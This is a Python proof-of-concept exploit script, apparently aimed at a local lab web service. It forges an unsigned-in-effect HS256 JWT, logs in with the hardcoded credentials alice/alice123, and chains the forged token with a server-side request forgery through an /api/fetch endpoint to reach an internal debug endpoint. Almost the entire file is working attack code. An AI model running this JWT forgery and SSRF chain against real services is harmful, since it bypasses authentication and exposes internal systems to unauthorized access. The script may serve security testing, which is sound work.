import json, hmac, hashlib, base64, time, urllib.request, urllib.error, urllib.parse

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def make_forged(sub="alice", role="user", tenant="t1"):
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"sub": sub, "role": role, "tenant": tenant, "exp": int(time.time()) + 3600}
    h = b64u(json.dumps(header, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    # signature not verified at runtime; use arbitrary base64url bytes
    sig = b64u(hmac.new(b"wrong-secret", f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

def req(method, url, token=None, data=None, timeout=10):
    headers = {}
    if token:
        headers["Authorization"] = "Bearer " + token
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        headers["Content-Type"] = "application/json"
    r = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return None, repr(e)

BASE = "http://127.0.0.1:8890"
frag = make_forged()
print("=== forged token:", frag[:40], "...")
print("=== payload:", b64u.__name__)

# 1) login real token (to show login works but lacks exp at L5)
st, b = req("POST", BASE + "/api/login", data={"username": "alice", "password": "alice123"})
print("\n[1] login alice/alice123 ->", st, b[:200])

# 2) baseline direct internal/debug without token
st, b = req("GET", BASE + "/api/internal/debug")
print("\n[2] direct /api/internal/debug (no token) ->", st, b[:200])

# 3) direct internal/debug with forged JWT (should be 403, only X-Internal-Token)
st, b = req("GET", BASE + "/api/internal/debug", token=frag)
print("\n[3] direct /api/internal/debug (forged JWT) ->", st, b[:200])

# 4) fetch endpoint with forged JWT targeting internal/debug (SSRF)
url = BASE + "/api/fetch?url=" + urllib.parse.quote(BASE + "/api/internal/debug", safe="")
st, b = req("GET", url, token=frag)
print("\n[4] SSRF /api/fetch -> http://127.0.0.1:8890/api/internal/debug ->", st)
print(b[:1500])
